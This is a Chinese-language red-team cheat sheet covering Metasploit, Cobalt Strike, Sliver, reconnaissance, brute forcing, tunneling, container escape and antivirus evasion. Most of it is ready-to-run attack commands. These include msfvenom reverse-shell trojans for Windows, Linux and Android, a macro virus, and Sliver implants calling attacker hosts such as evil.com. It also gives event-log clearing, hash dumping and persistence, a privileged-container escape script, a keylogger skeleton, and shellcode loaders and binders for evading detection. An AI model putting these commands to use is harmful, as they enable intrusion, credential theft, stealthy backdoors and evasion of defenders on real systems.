# 工具参考手册

> 整合 MSF&CS 手册、Sliver、Frida、Yakit、工具手册、环境搭建

---

## MSF (Metasploit) 使用手册

### 启动

```bash
msfconsole
msfdb run              # 带数据库一起启动
```

### 攻击常用命令

```bash
search ms17_010        # 搜索相关漏洞
use exploit/windows/smb/ms17_010_eternalblue  # 进入模块
set payload windows/x64/meterpreter/reverse_tcp  # 设置攻击载荷
info                   # 查看模块信息
show options           # 查看模块需要配置的参数
set RHOST 192.168.100.158  # 设置参数
exploit / run          # 攻击
```

### 生成木马（msfvenom）

**Windows 单次编码：**
```bash
msfvenom -a x86 --platform windows -p windows/meterpreter/reverse_tcp LHOST=10.10.10.10 LPORT=443 -b "\x00" -e x86/shikata_ga_nai -i 10 -f exe -o ./vip.exe
```

**Windows 多次编码：**
```bash
msfvenom -a x86 --platform windows -p windows/meterpreter/reverse_tcp LHOST=10.10.10.10 LPORT=443 -b "\x00" -e x86/shikata_ga_nai -i 20 | msfvenom -a x86 --platform windows -e x86/alphaupper -i 10 -f exe -o ./vip.exe
```

**以程序为模板生成：**
```bash
msfvenom -p windows/x64/meterpreter_reverse_tcp LHOST=1.1.1.1 LPORT=443 -f exe -o ./vip.exe -k -x demo.exe
```

**Linux 单次编码：**
```bash
msfvenom -p linux/x64/meterpreter_reverse_tcp LHOST=1.1.1.1 LPORT=443 -e x64/xor -i 10 -f elf -o ./payload
```

**宏病毒木马：**
```bash
msfvenom -a x86 --platform windows -p windows/meterpreter/reverse_tcp LHOST=10.10.10.10 LPORT=443 -b "\x00" -e x86/shikata_ga_nai -i 10 -f vba-exe
```

**Shellcode：**
```bash
# C 格式
msfvenom -p windows/x64/meterpreter/reverse_tcp -e x64/shikata_ga_nai -i 10 -f c -o payload.c LHOST=1.1.1.1 LPORT=443

# Python 格式
msfvenom -p windows/x64/meterpreter/reverse_tcp -e x64/shikata_ga_nai -i 10 -f py -o payload.py LHOST=1.1.1.1 LPORT=443

# RAW 格式
msfvenom -p windows/x64/meterpreter/reverse_tcp -f raw -o shell.raw LHOST=1.1.1.1 LPORT=443
```

**Android 木马：**
```bash
msfvenom -p android/meterpreter/reverse_tcp LHOST=10.0.0.1 LPORT=443 R > ./hack.apk
```

**msfvenom 参数详解：**
| 参数 | 说明 |
|------|------|
| `-a` | 指定系统位数（x86/x64） |
| `--platform` | 指定操作系统 |
| `-p` | 指定 payload |
| `-b` | 去掉坏字符 |
| `-e` | 指定编码器 |
| `-i` | 编码次数 |
| `-f` | 输出格式 |
| `-o` | 输出文件路径 |
| `-x` | 以某程序为模板 |
| `-k` | 保留模板原有功能 |

### 启动监听

```bash
use exploit/multi/handler
set payload windows/meterpreter/reverse_tcp     # Windows
set payload linux/x86/meterpreter/reverse_tcp   # Linux
set payload android/meterpreter/reverse_tcp     # Android
set LHOST 10.10.10.10
set LPORT 443
run
```

### Session 操作

```bash
background              # 挂起 session
sessions -l             # 查看所有 session
sessions -i 1           # 进入 session 1
sessions -k 1           # 关闭 session 1
```

### 后渗透常用命令

```bash
clearev                 # 清除事件日志
sysinfo                 # 查看目标主机信息
download <file>         # 下载文件
upload <file>           # 上传文件
getuid                  # 获取当前用户
getsystem               # 自动提权为 SYSTEM
screenshot              # 截图目标主机屏幕
run vnc                 # VNC 监控
ps                      # 查看进程
migrate <PID>           # 迁移进程
hashdump                # 获取密码哈希
```

### 模拟令牌

```bash
whoami /priv                        # 查看权限
load incognito                      # 加载 incognito 模块
list_tokens -g                      # 查看可用令牌
impersonate_token "BUILTIN\\Administrators"  # 模拟管理员令牌
getuid                              # 验证
migrate <services.exe_PID>         # 迁移至 services.exe
```

### 持续性后门

```bash
use exploit/windows/local/persistence
set SESSION 1
set STARTUP SYSTEM
run
```

---

## CS (Cobalt Strike) 使用手册

### Beacon 常用命令

```bash
sleep 5                     # 设置心跳 5 秒
net view                    # 显示内网主机
portscan 127.0.0.1          # 端口扫描
```

### CS & MSF 联动

**CS → MSF：**
```bash
# MSF 操作
use exploit/multi/handler
set payload windows/meterpreter/reverse_http
set LHOST 10.0.0.1
set LPORT 8080
run

# CS 操作
# 建立外部监听器 → 发送会话至该监听器
```

**MSF → CS：**
```bash
# CS 操作：建立 HTTP 监听器

# MSF 操作
use exploit/windows/local/payload_inject
set payload windows/meterpreter/reverse_http
set lhost <CS_Server_IP>
set lport 4444
set DisablePayloadHandler True
set PrependMigrate True
set session 1
run
```

---

## Sliver 使用

### 基础服务器操作

```bash
sliver > exit
sliver > help [command]
sliver > update
sliver > version
sliver > operators
```

### 监听器

```bash
# MTLS
sliver > mtls --lport 8888 --lhost 0.0.0.0 --persistent

# HTTP
sliver > http --lport 80 --lhost 0.0.0.0 --domain evil.com --website blog --persistent

# HTTPS (Let's Encrypt)
sliver > https --lport 443 --domain evil.com --website corp --lets-encrypt --persistent

# DNS
sliver > dns --lport 53 --lhost 0.0.0.0 --domain evil.com --persistent

# WireGuard
sliver > wg --lport 53 --lhost 0.0.0.0 --key-port 1337 --nport 8888 --persistent
```

### Payload 生成

```bash
# 基本生成
sliver > generate --mtls attacker.com --os windows --arch amd64 --save implant.exe

# 高级选项
sliver > generate --http legit.com --canary detect.attacker.com \
    --limit-datetime "2023-12-31T23:59:59Z" \
    --evasion --skip-symbols --traffic-encoders gzip,base64 \
    --format shared --save implant.dll

# Beacon
sliver > generate beacon --mtls attacker.com --os windows --arch amd64 --save beacon.exe
```

### 网站伪装

```bash
sliver > websites add-content --website corp --web-path / --content ./legit-site/
sliver > https --website corp --domain legitimate-looking-domain.com
```

### 会话与信标

```bash
sliver > sessions                        # 列出会话
sliver > sessions --interact [id]        # 交互
sliver > beacons watch                   # 监控信标
sliver > beacons prune                   # 清理过期信标
```

---

## Frida 使用

```bash
# 列出应用
frida-ps -Uai        # 所有已安装应用
frida-ps -Ua         # 正在运行的应用

# Hook
frida -U -n "App名称" -l hook.js
frida -U -n "App名称" --realm emulated -l demo.js
```

### 安装

```bash
pip install frida==16.1.7
pip install frida-tools==12.3.0

# Android 设备端
adb shell getprop ro.product.cpu.abi   # 确认架构
# 下载对应 frida-server: https://github.com/frida/frida/releases
adb push frida-server /data/local/tmp/frida
adb shell
chmod +x /data/local/tmp/frida
```

---

## Yakit 代码片段

### 自动请求 Flask 解密数据包

```javascript
hijackHTTPRequest = func(isHttps, url, req, forward, drop) {
    if str.Contains(string(req), "/*") {
        body_str = string(poc.GetHTTPPacketBody(req))
        decrypt, err = poc.Post(
            "http://127.0.0.1:5000/decrypt",
            poc.https(false),
            poc.postData("data=%v" % codec.EncodeUrl(body_str)),
            poc.header("Content-Type", "application/x-www-form-urlencoded")
        )
        data = decrypt.GetBody()
        req = str.ReplaceAll(req, body_str, data)
        forward(poc.FixHTTPRequest(req))
    }
}
```

---

## 工具使用手册

### 主域名收集

| 工具 | URL |
|------|-----|
| 站长之家备案查询 | https://icp.chinaz.com/ |
| 站长之家 whois | https://whois.chinaz.com/ |
| 同注册者域名查询 | https://website.informer.com/ |

### 子域名收集

```bash
# OneForAll
python oneforall.py --target example.com run
python oneforall.py --targets ./domains.txt run

# ESD
esd -d qq.com

# Google Dorks
site:baidu.com                  # 搜索子域名
intitle:"index of"              # 目录列表
inurl:admin                     # URL 中含 admin
filetype:pdf confidential       # 敏感文档
```

### 端口扫描

```bash
# fscan
./fscan -h 10.0.0.1
./fscan -hf ips.txt

# masscan
masscan -p80,8080-8100 10.0.0.0/8 --max-rate 10000 --banners -oJ result.json
masscan -p0-65535 -iL ip.txt --max-rate 10000

# RustScan
rustscan --ulimit 5000 -a ip.txt
rustscan -g -a ./live_ip       # Greppable 输出

# nmap
nmap -sT --min-rate 10000 -p- <target>
nmap -sT -sC -sV -O -p85 <target>
nmap --script=vuln -p80 <target>
nmap -T4 -A -v -Pn <target>
nmap -p 445 --script=smb-enum-shares.nse,smb-enum-users.nse <target>
```

### CDN 识别

```bash
Eeyes.exe -l subdomain.txt
```

### 指纹扫描

```bash
# whatweb
whatweb -v 192.168.233.120
whatweb -v -a 4 192.168.233.120     # -a: 扫描等级 1-4

# ObserverWard
observer_ward -u                     # 更新指纹库
observer_ward -t <url>               # 单地址
observer_ward -f url.txt             # 批量
observer_ward -f url.txt -c 1.csv    # 导出 CSV

# EHole
EHole fofaext -l ip.txt
EHole finger -l url.txt

# TideFinger
TideFinger -h 192.0.0.1/24 -p 80 -np -nobr -nopoc
TideFinger -uf url.txt -nobr -nopoc -pt 120
```

### 信息整理自动化

```bash
# gittyleaks（扫描 Git 泄露）
gittyleaks --path ./
gittyleaks --path ./path/to/file --output results.json

# JSFinder（从 JS 中提取 URL/子域名）
python JSFinder.py -u http://www.xx.com -d       # -d 深度爬取
python JSFinder.py -f text.txt -j

# githacker（.git 泄露利用）
githacker --brute --url http://target/.git --output-folder ~/

# gowitness（网页截图）
gowitness single https://www.google.com/
gowitness scan --cidr 192.168.0.0/24 --threads 20
gowitness nmap -f nmap.xml --open --service-contains http

# EyeWitness
./EyeWitness.py -f url.txt --timeout 30
```

### 快速打点（漏洞扫描）

```bash
# pocsuite3
pocsuite -u http://example.com -r example.py -v 2
pocsuite -f batch.txt --plugins poc_from_pocs,html_report
pocsuite -u 10.0.0.0/24 -r example.py

# nuclei
nuclei -severity critical,high -list http_urls.txt
nuclei -severity critical,high -u http://target
nuclei -ut                                             # 更新模板

# Xray
xray webscan --listen 127.0.0.1:7777 --html-output result.html

# Vscan
vscan -host 127.0.0.1
vscan -host 127.0.0.1 -p 7001,7002
vscan -host 127.0.0.1 -proxy socks5://127.0.0.1:1080

# POC-bomber
python3 pocbomber.py -u http://xxx.xxx.xx
python3 pocbomber.py -f url.txt -o report.txt
python3 pocbomber.py -f url.txt --poc="thinkphp2_rce.py" --attack
```

### 目录扫描

```bash
# dirsearch
python dirsearch.py -u http://target
python dirsearch.py --random-agent -r -l url.txt
# -e: 指定语言, -w: 字典, -r: 递归, --subdirs: 子目录

# gobuster
gobuster dir -u http://target -w /usr/share/dirbuster/wordlists/directory-list-2.3-medium.txt
gobuster dir -u http://target -w wordlist.txt -x php,sh,txt,cgi,html,css,js,py
gobuster vhost -u "http://example.thm" -w /path/to/wordlist
gobuster dns -d example.thm -w /path/to/wordlist
# --exclude-length 9360: 排除特定长度响应
# -t 50: 线程, -k: 忽略 SSL, -r: 递归
```

### 爆破枚举

```bash
# hydra
hydra -l user -P rockyou.txt -s 2222 ssh://target
hydra -L users.txt -p "Password123" rdp://target
hydra -L users.txt -P pass.txt ftp://target -t 4
hydra -L users.txt -P pass.txt mysql://target -t 4
hydra -l user -P rockyou.txt target http-post-form "/login.php:user=^USER^&pass=^PASS^:F=incorrect"

# john
john --format=NT --wordlist=rockyou.txt hash.txt
john hash.txt --show            # 显示已破解结果
ssh2john id_rsa > hash && john hash --wordlist=rockyou.txt

# hashcat
hashcat -m 1000 -a 0 hash.txt rockyou.txt
hashcat -m 1000 -a 3 hash.txt ?u?l?l?l?l?l?l?l?d   # 掩码攻击
hashcat -m 18200 hash.txt wordlist.txt --force        # ASREPRoast
hashcat -m 13100 hash.txt wordlist.txt --force        # Kerberoast
```

### sqlmap

```bash
sqlmap -u "http://target/page.php?id=1"
sqlmap -u "http://target" --data="user=admin&pass=123"   # POST
--dbs                           # 显示所有数据库
-D <db> --tables               # 显示表
-T <table> --columns           # 显示字段
-C <col1>,<col2> --dump        # 导出数据
--os-shell                      # 获取系统 Shell
--dbms mysql                    # 指定数据库类型
--level 3 --risk 2              # 提高探测等级
--random-agent                  # 随机 UA
--threads=5                     # 多线程
--batch                         # 默认选项
```

### 代理与隧道

```bash
# Chisel
./chisel server -p 6666 --reverse                     # VPS 服务端
chisel.exe client VPS:6666 R:socks                     # SOCKS 代理
chisel.exe client VPS:6666 R:0.0.0.0:8888:192.168.x.x:22  # SSH 转发

# SSH 隧道
ssh -N -L 0.0.0.0:4455:target:445 user@target         # 本地端口转发
ssh -N -R 127.0.0.1:2080:10.4.50.215:5432 user@vps    # 远程端口转发
ssh -N -D 0.0.0.0:2080 user@target                     # 动态 SOCKS

# socat
socat -ddd TCP-LISTEN:2345,fork TCP:target:5432

# netsh (Windows)
netsh interface portproxy add v4tov4 listenport=2222 listenaddress=<local> connectport=22 connectaddress=<remote>

# GOST
nohup gost -L=:60531 &
```

---

## 环境搭建

### Docker 基础

```bash
curl -fsSL https://get.docker.com -o get-docker.sh
sudo sh get-docker.sh
sudo systemctl start docker && sudo systemctl enable docker
```

**常用命令：**
```bash
docker pull ubuntu:22.04                      # 拉取镜像
docker image ls                               # 列出镜像
docker image rm <image>                       # 删除镜像
docker run -d -p 80:80 --name myapp <image>   # 运行容器
docker run -it --rm <image> /bin/bash         # 交互式运行
docker run -v /host/dir:/container/dir <image>  # 挂载卷
docker ps -a                                  # 列出所有容器
docker exec -it <container> /bin/bash         # 进入容器
```

**Dockerfile 语法：**
```dockerfile
FROM ubuntu                          # 基础镜像
RUN apt update && apt install nginx  # 运行命令
COPY /local/path /container/path     # 复制文件
WORKDIR /app                         # 工作目录
CMD ["nginx", "-g", "daemon off;"]   # 启动命令
EXPOSE 80                            # 暴露端口
```

**Docker Compose：**
```yaml
version: '3.3'
services:
  web:
    build: ./web
    networks:
      - ecommerce
    ports:
      - '80:80'
  database:
    image: mysql:latest
    networks:
      - ecommerce
    environment:
      - MYSQL_DATABASE=ecommerce
      - MYSQL_ROOT_PASSWORD=helloword
networks:
  ecommerce:
```

### 容器安全

**容器漏洞：**
- 硬编码凭据（数据库密码等）
- 不同 Docker 版本的逃逸漏洞

**特权容器逃逸：**
```bash
capsh --print                          # 列出特权 Docker 的功能
mkdir /tmp/cgrp && mount -t cgroup -o rdma cgroup /tmp/cgrp && mkdir /tmp/cgrp/x
echo 1 > /tmp/cgrp/x/notify_on_release
host_path=`sed -n 's/.*\perdir=\([^,]*\).*/\1/p' /etc/mtab`
echo "$host_path/exploit" > /tmp/cgrp/release_agent
echo '#!/bin/sh' > /exploit
echo "cat /home/cmnatic/flag.txt > $host_path/flag.txt" >> /exploit
chmod a+x /exploit
sh -c "echo \$\$ > /tmp/cgrp/x/cgroup.procs"
```

**通过暴露的 Docker 守护程序逃逸：**
```bash
groups                                              # 查看是否在 docker 组
find / -name docker.sock                            # 寻找 Docker 套接字
docker run -v /:/mnt --rm -it alpine chroot /mnt sh # 挂载宿主机
```

**远程 Docker API 利用：**
```bash
nmap -sV -p 2375 <target>                    # 扫描 Docker API
curl http://target:2375/version              # 确认
docker -H tcp://target:2375 ps               # 远程执行 Docker 命令
```

**滥用命名空间逃逸：**
```bash
nsenter --target 1 --mount --uts --ipc --net /bin/bash
# --target 1: PID 1 的命名空间（宿主机 init）
# --mount: 挂载命名空间
# --uts: UTS 命名空间（主机名）
# --ipc: 进程间通信命名空间
# --net: 网络命名空间
```

---

## 扩展 Cobalt Strike（CRTO I Ch28）

### Aggressor Script 基础

- Cobalt Strike 的脚本语言，基于 Sleep
- 可扩展 UI、自动化操作、添加新命令

### Artifact Kit

用于自定义 Beacon payload 的生成方式：
```bash
# 构建自定义 artifact
cd arsenal-kit/kits/artifact
./build.sh pipe VirtualAlloc 271360 5 true true /tmp/dist
```

### Sleep Mask Kit

自定义 Beacon 内存混淆：
```bash
cd arsenal-kit/kits/sleepmask
sudo ./build.sh /tmp/sleepmask
```

### Malleable C2 关键配置

```
# 全局选项
set useragent "Mozilla/5.0 (Windows NT 10.0; Trident/7.0; rv:11.0) like Gecko";
set host_stage "false";          # 禁用 staging
set tasks_max_size "2097152";    # 增大任务限制

# HTTP 配置
http-get {
    set uri "/___utm.gif";
    client {
        # 自定义参数
        parameter "utmac" "UA-2202604-2";
        metadata {
            base64url;
            prepend "__utma";
            parameter "utmcc";
        }
    }
    server {
        output {
            base64url;
            prepend "GIF89a";
            print;
        }
    }
}

# Stage 配置
stage {
    set userwx "false";          # RW→RX, 避免 RWX
    set cleanup "true";          # 清理反射加载器
    set sleep_mask "true";       # 启用睡眠混淆
    set stack_spoof "true";      # 启用栈欺骗
}

# 进程注入配置
post-ex {
    set spawnto_x64 "%windir%\\sysnative\\wbem\\WmiPrvSE.exe";
    set spawnto_x86 "%windir%\\syswow64\\wbem\\WmiPrvSE.exe";
}
```

---

## Pentest+ 认证参考

### Python 渗透测试脚本

**子域名扫描：**
```python
import requests, concurrent.futures, argparse

def subdomain_enum(domain, word_list, thread):
    def check(sub, domain):
        try:
            requests.get(f"http://{sub}.{domain}")
            print(f"Valid: {sub}.{domain}")
        except:
            pass
    with concurrent.futures.ThreadPoolExecutor(max_workers=int(thread)) as ex:
        futures = [ex.submit(check, sub, domain) for sub in word_list]
        concurrent.futures.wait(futures)
```

**目录扫描：**
```python
def dir_enum(url, prefix, dir_str, suffix):
    r = requests.get(f"{url}/{prefix}{dir_str}{suffix}")
    if r.status_code != 404:
        print(f"Valid: {url}/{prefix}{dir_str}{suffix} [{r.status_code}]")
```

**端口扫描：**
```python
import socket
def probe_port(ip, port):
    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    sock.settimeout(0.5)
    return sock.connect_ex((ip, port))
```

**ARP 网络扫描：**
```python
from scapy.all import Ether, ARP, srp
packet = Ether(dst="ff:ff:ff:ff:ff:ff")/ARP(pdst=ip_range)
ans, _ = srp(packet, timeout=2, iface=interface, inter=0.1)
```

### 键盘记录器框架

```python
import keyboard, hashlib, base64
from cryptography.fernet import Fernet

class Keylogger:
    def encrypt(self, data):
        return base64.b64encode(self.aes.encrypt(data.encode())).decode()
    def start(self):
        keyboard.on_press(self.callback)
        keyboard.wait()
```

---

## 免杀技巧

### Rust 加载器

```bash
# rs_shellcode
wget https://github.com/b1tg/rs-shellcode/releases/download/0.1.0/rs_shellcode.exe
rs_shellcode.exe -f shell.raw
```

### Go 语言启动器

```go
package main
import ("log"; "os/exec"; "syscall")
func main() {
    cmd := exec.Command(".\\loader.exe", "-f", "shellcode.raw")
    cmd.SysProcAttr = &syscall.SysProcAttr{HideWindow: true}
    err := cmd.Run()
    if err != nil { log.Fatalf("cmd.Run() failed with %s\n", err) }
}
```

```bash
go build -ldflags "-H windowsgui -w -s" main.go
```

### Shellcode 免杀

- http://bypass.tidesec.com/ — 在线 Shellcode 免杀
- GoFileBinder：打包捆绑 `GoFileBinder.exe 木马.exe xxx.txt`
- Shellter：动态注入 `shellter`

### 520_APK_HOOK（Android）

```bash
git clone https://github.com/chixiaome/520apkhook
python3 hook.py --lhost 192.168.0.21 --lport 1433 -n ./base.apk
msfconsole -r handler.rc
```
